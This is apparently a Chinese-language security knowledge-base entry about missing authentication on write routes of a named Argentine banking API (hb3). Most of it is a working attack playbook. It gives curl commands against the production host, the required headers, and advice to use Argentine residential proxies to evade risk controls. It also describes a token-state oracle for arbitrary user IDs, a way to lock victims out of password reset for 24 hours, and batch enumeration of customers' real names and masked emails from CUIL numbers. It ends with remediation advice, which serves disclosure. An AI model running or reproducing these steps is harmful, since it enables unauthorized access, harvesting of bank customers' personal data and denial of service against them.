# hb3 /api/usuarios/** 写型路由未挂鉴权过滤器：匿名 == guest（逐字节）

## 一句话
hb3 的 `/api/usuarios/**`（用户安全操作控制器）下有一批**写型路由根本没挂鉴权过滤器**：
**不带任何 Authorization** 的匿名请求，与携带一个刚登录的 ROLE_GUEST Bearer 的请求，
返回 **状态码 / 响应头 / 响应体逐字节相同**，且响应来自**业务层**（`USR_*` 业务码）而非鉴权层。

既有的同族发现（kb 748 / 642 / 526）都假设「先注册一个 guest、拿 Bearer」——
本条把前置条件降到 **零凭据**。

## 与既有条目的边界（别重复造）
| 已有条目 | 覆盖 | 本条增量 |
|---|---|---|
| kb 748 `hb3-activacion-cuil-...-otp-oracle` | `/activacion/cuil` 只校验 JWT、不校验归属 → 姓名+掩码邮箱+OTP 投递 | CUIL 部分同源；本条补「匿名等价」的通用鉴定方法（本条材料内 CUIL 仍以 guest Bearer 取证） |
| kb 642 `hb3-activacion-rp-token-...` | `rp/token` 只校验 JWT、失败计数落在受害者 → 24h 锁定 DoS | 本条证明该路由**连 JWT 都不校验**（匿名即得 409 BLP005） |
| kb 526 `hb3-redlink-migracion-alias-...` | `migracion/{uid}/alias` 按 body.cuit 读他人别名（校验 uid==JWT.sub） | 本条给出「有过滤 vs 无过滤」两条路由的对照判据 |
| 本条 | 5 条写型路由匿名直达业务层 + 逐字节对比法 + 状态机三态 | — |

## 影响
1. **零成本侦察/越权**：不需要注册账号（也就不会留下自建账号这条痕迹），匿名即可对任意 uid 调用改密/解锁令牌相关写型路由。
2. **改密令牌状态机 oracle**：可对任意 uid 判定三态并用返回码批量给客户打标签。
3. **可推进受害者状态**：对处于令牌比对态的 uid 连投错误 token → 累加受害者失败计数 → 24h 锁定（DoS 细节见 kb 642）。
4. **同面 CUIL→PII**：同一批漏配路由族里，`activacion/cuil` 可用任意 guest Bearer 按任意 CUIL 取真实姓名+掩码邮箱（见 kb 748）。
5. 不能直接接管：OTP 只投到客户预留邮箱。

## 前置条件
1. hb3 API 公网可达（本例 `https://hb3.redlink.com.ar`）。
2. 出口必须是**阿根廷 IP**（住宅优先，本例 `socks5h://127.0.0.1:17890`）；非 AR 出口通常表现为超时/风控页，不是业务码。
3. 头契约（缺任一头会落到网关壳，看起来像"没漏洞"）：
   `X-Fiid: 0903`、`X-Channel-Id: HB3DE`、`X-App-Version: 1.0.18`、
   `X-Device-Fingerprint: <32hex>`、`X-Timestamp: <epoch-ms>`、`X-Request-Id`、`X-Tracking-Id`。
4. 客户端别被本机系统代理污染：Python `requests.Session().trust_env = False` + 显式 proxies；
   curl 加 `--noproxy '*'` 后手动指定代理。否则代理页会造出假 200。

## 鉴定方法（核心技巧）：匿名 vs guest 逐字节对比
不要用"匿名也返回 200"来下结论，要用 **cmp 字节相等**：

```bash
H_='-H Content-Type:application/json -H X-Fiid:0903 -H X-Channel-Id:HB3DE
    -H X-App-Version:1.0.18 -H X-Device-Fingerprint:<32hex>
    -H X-Request-Id:<uuid4> -H X-Tracking-Id:<uuid4>'

# A) 匿名
curl -sS -o anon.body -D anon.hdr -w '%{http_code}\n' \
  -X POST "https://hb3.redlink.com.ar/api/usuarios/<UID>/activacion/rp/token" \
  $H_ -H "X-Timestamp: $(date +%s%3N)" -d '{"token":"111111"}'

# B) 带 fresh guest Bearer（仅作对照）
curl -sS -o guest.body -D guest.hdr -w '%{http_code}\n' \
  -X POST "https://hb3.redlink.com.ar/api/usuarios/<UID>/activacion/rp/token" \
  $H_ -H "X-Timestamp: $(date +%s%3N)" -H "Authorization: Bearer <GUEST_JWT>" -d '{"token":"111111"}'

cmp anon.body guest.body && echo "== MISSING-AUTH-FILTER =="
```

判读：
- `cmp` 相同 **且** body 是 `{"code":"USR_..."}` 业务错误 → 该路由**没有鉴权过滤器**。
- 匿名 401/403、guest 得业务码 → 过滤器在位、只是缺归属校验（回到 kb 642 的结论，不要误报成本条）。

> 注意：`X-Timestamp` 参与签名/校验，两次请求要各自取当前毫秒；若服务端把 timestamp 写进响应，先确认它不影响 body 才可做 cmp。

## 已取证：5 条匿名可直达业务层的写型路由
| 路由 | 语义 | 匿名回显 |
|---|---|---|
| `POST /api/usuarios/{uid}/activacion/rp/token` | 改密令牌校验 | `409 USR_BLP005`（已 24h 锁定）或 `400 USR_ACT001`（在令牌比对） |
| `GET\|POST /api/usuarios/{uid}/desbloqueo/token` | 解锁令牌查询 | 业务码 |
| `GET\|POST /api/usuarios/{uid}/desbloqueo/token/{hasOperacion}/reenvio` | 解锁令牌重投 | 业务码 |
| `POST /api/usuarios/autenticacion/{uid}/token/rp/reenvio` | 改密令牌重投 | 业务码 |
| `PUT /api/usuarios/{uid}/alias/blanqueo/{hasOperacion}` | 别名解锁 | **HTTP 200 承载业务错误**（别只看状态码） |

全部满足：不带 Authorization 与带 guest Bearer 的响应逐字节相同。

## 令牌状态机 oracle
```json
HTTP 403 {"code":"USR_BLP012_ERROR_PASO_INVALIDO"}                  // uid 不在改密/解锁流程
HTTP 400 {"code":"USR_ACT001_ERROR_TOKEN_INVALIDO"}                 // 在令牌比对态（计数 +1）
HTTP 409 {"code":"USR_BLP005_ERROR_MAXIMO_INTENTOS_TOKEN",
          "message":"Alcanzaste la cantidad de intentos permitidos. Podrás hacerlo nuevamente en 24 hs."}
                                                                    // 已锁 24h
```
同一 uid 的状态会随时间迁移（例：早期 `400 USR_ACT001` 的 uid，隔天变为 `409 USR_BLP005`），
这本身就是"响应确实来自真实业务状态"的旁证，也是排除软 404/统一拦截的对照。

## 同面 CUIL oracle（本条以 guest Bearer 取证）
```http
POST /api/usuarios/<MY_UID>/activacion/cuil
Content-Type: application/json

{"cuil":"<11 位阿根廷 CUIL>"}
```
| 响应 | 含义 |
|---|---|
| `200 {"cliente":true,"name/email":...,"usuarioId":<路径uid>}` | 真实客户；姓名 + 掩码邮箱泄露；OTP 发往客户邮箱 |
| `400 USR_ACT013_ERROR_CUIIT_YA_EXISTE` | 该 CUIL 已激活/已存在 |
| `400 USR_ACT007_ERROR_CUIL_NO_ENCONTRADO` | 非本行客户 |
| `400 USR_ACT022` | 在册但无可用邮箱 |

归属校验缺失的硬证据：**只改路径 uid、body 不变，响应体逐字相同**；
回显的 `usuarioId` 恒等于路径值，与 body 里的 CUIL 无关。
批量时路径与 Bearer 固定、只换 body.cuil，限速 ≥1s。

## 关联面（对照，不用它证明本条）
`POST /api/usuarios/migracion/{uid}/alias {"cuit":"<CUIT>","fiid":"0903"}`
- 路径 uid 必须等于 JWT.sub，否则 `500` + Oracle HTML 异常页 → **它校验了会话**
- body 的 cuit 任意 → `200 {"alias":["<真实登录别名>"]}` → CUIT→登录名枚举（详见 kb 526）

这一正一反两条路由放在一起，正好说明问题不是"全站无鉴权"，而是**逐接口漏挂**：
资料域 `GET /api/usuarios/personal/{uid}/datos` 同条件 `403 USR_SEC000`（有归属校验）。

## 失败常见原因
- 非 AR 出口 → 风控/超时，先换 AR 住宅复测。
- 缺 `X-Fiid` / `X-App-Version` / `X-Timestamp` → 落到网关壳，被误判为"已修复"。
- 只看状态码：本族大量用 `HTTP 200` 承载 `{"code":"USR_..."}`，必须解析 body。
- 换路径 uid 得 `500` → 该路由属于"校验 JWT.sub==路径 uid"的那一半，换条路由继续，不代表面不存在。
- 把 `403 USR_BLP012` 当成"归属校验生效"——它是"该 uid 不在流程"，不是鉴权拒绝。
- 对真实客户 uid 连投错 token 会真实锁死其改密 24h，测试只对自控 uid 连发。

## 红线（复现时自我约束）
- PII 只做存在性证明，不批量落盘真实姓名/邮箱；报告里打码。
- 令牌状态机对真实客户 uid 每题一次即止，不推进、不刷计数。

## 修复建议
1. 在网关/过滤器层按 `/api/usuarios/**` 前缀做**默认拒绝**（allow-list），逐条显式放行，而不是逐条补。
2. 所有带 `{uid}` 的路由统一注入「JWT.sub == 路径 uid」校验；无会话一律 401。
3. `activacion/cuil` 不接受客户端指定 CUIL，改由服务端按会话绑定的客户主键查询。
4. 失败计数按「调用者 + 目标」维度分别限速，锁定不得阻断受害者自己重新发起。
5. 敏感响应用统一外包封，禁止用 HTTP 200 承载业务错误（减少 oracle 与误判）。